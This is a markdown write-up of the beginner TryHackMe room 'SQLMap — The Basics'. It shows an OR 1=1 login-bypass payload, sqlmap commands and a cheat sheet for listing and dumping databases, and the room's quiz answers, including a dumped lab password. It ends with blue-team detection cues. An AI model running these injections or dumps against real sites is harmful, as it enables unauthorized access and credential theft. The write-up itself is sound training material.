<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-cyber-security-101-09-offensive-security-tooling-04-sqlmap-the-basics.svg" alt="SQLMap — The Basics banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: SQLMap — The Basics

**Path:** Offensive Security Tooling  
**Module Type:** Hands-on (Web Exploitation)  
**Difficulty:** Beginner  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/sqlmapthebasics"><img src="https://cdn-images.tryhackme.com/room-icons/sqlmapthebasics-1785241453342.png" width="110" alt="SQLMap: The Basics room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/sqlmapthebasics"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Easy-2ea44f?style=for-the-badge" alt="Difficulty: Easy">
</p>
<!-- /viz:icons -->

---

# Summary

This room introduces **SQL Injection** and demonstrates how to exploit it using **SQLMap**, an automated tool.

It explains:
- How web apps interact with databases  
- How SQL Injection works  
- How attackers bypass authentication  
- How SQLMap automates exploitation  

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Databases & SQL basics | ✔ |
| 2 | SQL Injection | Manual exploitation | ✔ |
| 3 | SQLMap Tooling | Automation | ✔ |
| 4 | Practical | Real exploitation | ✔ |

---

# Key Concepts Covered

- Database interaction (DBMS)  
- SQL query structure  
- Input validation failures  
- Authentication bypass  
- SQL Injection techniques  
- Automated exploitation (SQLMap)  
- Data extraction (DB → Tables → Records)  

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart TD
    n0("Input parameter")
    n1("Unsanitised query")
    n2("SQL injection")
    n3("SQLMap automates")
    n4("Database dumped")
    n0 --> n1
    n1 --> n2
    n2 --> n3
    n3 --> n4
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c1
    class n2 c2
    class n3 c4
    class n4 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((SQLMap — The Basics))
    Introduction
      Databases & SQL basics
    SQL Injection
      Manual exploitation
    SQLMap Tooling
      Automation
    Practical
      Real exploitation
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 1: Introduction

**Room Objective:**  
Understand how websites interact with databases.

---

### Q1: Language used between web app and database?

`sql`

> [!NOTE]
> **Explanation:**  
> Structured Query Language (SQL) is used to interact with databases.

---

### Key Learning

- Websites store user data in databases  
- SQL queries retrieve and validate data  
- Login systems depend on SQL queries  

---

### Example Query

SELECT * FROM users WHERE username='John' AND password='password';

---

### Insight

> [!TIP]
> Authentication = database query validation

---

### Common Struggles

> [!WARNING]
> - Not understanding backend flow  
> - Treating login as frontend-only  

---

## Task 2: SQL Injection Vulnerability

**Room Objective:**  
Understand how SQL Injection works.

---

### Vulnerable Query

SELECT * FROM users WHERE username='John' AND password='abc';

---

### Injection Example

Password:

abc' OR 1=1;-- -

---

### Resulting Query

SELECT * FROM users WHERE username='John' AND password='abc' OR 1=1;-- -

---

### Q1: Boolean operator allowing one true condition?

`or`

> [!NOTE]
> **Explanation:**  
> OR makes query true if any condition is true.

---

### Q2: Is 1=1 always true?

`YEA`

> [!NOTE]
> **Explanation:**  
> Logical condition always evaluates to true.

---

### Key Learning

- Improper input validation → vulnerability  
- OR 1=1 bypasses authentication  
- -- comments out remaining query  

---

### Insight

> [!TIP]
> SQL Injection = manipulating query logic

---

### Common Struggles

> [!WARNING]
> - Not understanding query structure  
> - Missing role of `'` (quote breaking)  
> - Confusing AND vs OR behavior  

---

## Task 3: SQLMap (Automated Exploitation)

**Room Objective:**  
Use SQLMap to automate SQL Injection.

---

### What is SQLMap?

- Tool to:
  - Detect SQL injection  
  - Exploit vulnerabilities  
  - Extract database data  

---

### Basic Scan

sqlmap -u http://target.com/page?id=1

---

### Q1: Flag to extract databases?

`--dbs`

> [!NOTE]
> **Explanation:**  
> Lists all available databases.

---

### Q2: Command to extract tables from "members"?

`sqlmap -u http://sqlmaptesting.thm/search/cat=1 -D members --tables`

> [!NOTE]
> **Explanation:**  
-D specifies database, --tables lists tables.

---

### Important Flags

| Flag | Purpose |
|------|--------|
| -u | Target URL |
| --dbs | List databases |
| -D | Select database |
| --tables | List tables |
| -T | Select table |
| --dump | Dump data |

---

### Workflow

1. Detect injection  
2. Extract databases  
3. Extract tables  
4. Dump records  

---

### Insight

> [!TIP]
> SQLMap turns manual exploitation → automated workflow :contentReference[oaicite:0]{index=0}  

---

### Common Struggles

> [!WARNING]
> - Not identifying vulnerable parameters  
> - Wrong URL format  
> - Not increasing scan depth (--level=5)  

---

## Task 4: Practical Exploitation

**Room Objective:**  
Exploit real vulnerable application.

---

### Target

http://MACHINE_IP/ai/login

---

### Extracted URL

http://MACHINE_IP/ai/includes/user_login?email=test&password=test

---

### Key Findings

---

### Q1: Number of databases?

`6`

> [!NOTE]
> **Explanation:**  
> Enumerated using --dbs.

---

### Q2: Table in "ai" database?

`user`

> [!NOTE]
> **Explanation:**  
> Extracted using -D ai --tables.

---

### Q3: Password of test@chatai.com?

`12345678`

> [!NOTE]
> **Explanation:**  
> Dumped using -T user --dump.

---

### Insight

> [!TIP]
> Full compromise path:
> GET param → SQLi → DB dump → credentials

---

### Common Struggles

> [!WARNING]
> - Not capturing GET request properly  
> - Skipping browser network inspection  
> - Ignoring SQLMap prompts  

---

# Tools Used

- SQLMap  
- Browser DevTools (Network tab)  
- Web application (vulnerable target)  

---

# Commands Cheat Sheet

Basic scan

sqlmap -u <url>

List databases

sqlmap -u <url> --dbs

List tables

sqlmap -u <url> -D <db> --tables

Dump data

sqlmap -u <url> -D <db> -T <table> --dump

Advanced scan

sqlmap -u <url> --level=5

POST request testing

sqlmap -r request.txt

---

# Reflection

This module connects:

> **Web input → Database → Data compromise**

Key takeaways:

- SQL Injection is **logic manipulation**  
- Input validation is critical  
- SQLMap simplifies exploitation  
- Data extraction follows a structured workflow  

---

### From a Blue Team / SOC POV

- Suspicious query patterns (OR 1=1)  
- Unexpected database dumps  
- High-frequency automated requests  
- Unusual parameter manipulation
